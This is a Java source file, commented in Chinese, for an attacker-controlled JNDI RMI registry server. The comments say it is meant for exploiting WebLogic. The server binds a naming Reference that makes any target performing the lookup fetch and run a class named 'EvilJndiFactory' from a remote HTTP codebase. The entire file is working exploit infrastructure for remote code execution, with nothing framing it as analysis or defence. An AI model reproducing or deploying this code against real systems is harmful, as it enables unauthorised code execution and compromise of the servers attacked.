import com.sun.jndi.rmi.registry.ReferenceWrapper;

import javax.naming.Reference;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class JndiRmiReferenceServer {
    public static void main(String[] args) throws Exception {
        // RMI Registry 监听端口，WebLogic 会通过 rmi://host:port/name 访问这里。
        int port = args.length > 0 ? Integer.parseInt(args[0]) : 1099;

        // 恶意 ObjectFactory 的 HTTP 地址，必须以 / 结尾。
        String codebase = args.length > 1 ? args[1] : "http://127.0.0.1:8000/";

        // JNDI 名称，和 payload 里的 rmi://host:port/name 最后一段保持一致。
        String name = args.length > 2 ? args[2] : "exp";

        // 目标 lookup 到这个 Reference 后，会从 codebase 加载恶意类 `EvilJndiFactory`。
        Reference reference = new Reference("EvilJndiFactory", "EvilJndiFactory", codebase);

        // 创建 RMI 注册类并绑定 ReferenceWrapper 到 JNDI 名称。
        Registry registry = LocateRegistry.createRegistry(port);
        registry.bind(name, new ReferenceWrapper(reference));

        System.out.println("JNDI RMI server listening: rmi://0.0.0.0:" + port + "/" + name);
        System.out.println("HTTP codebase: " + codebase);
        Thread.sleep(Long.MAX_VALUE);
    }
}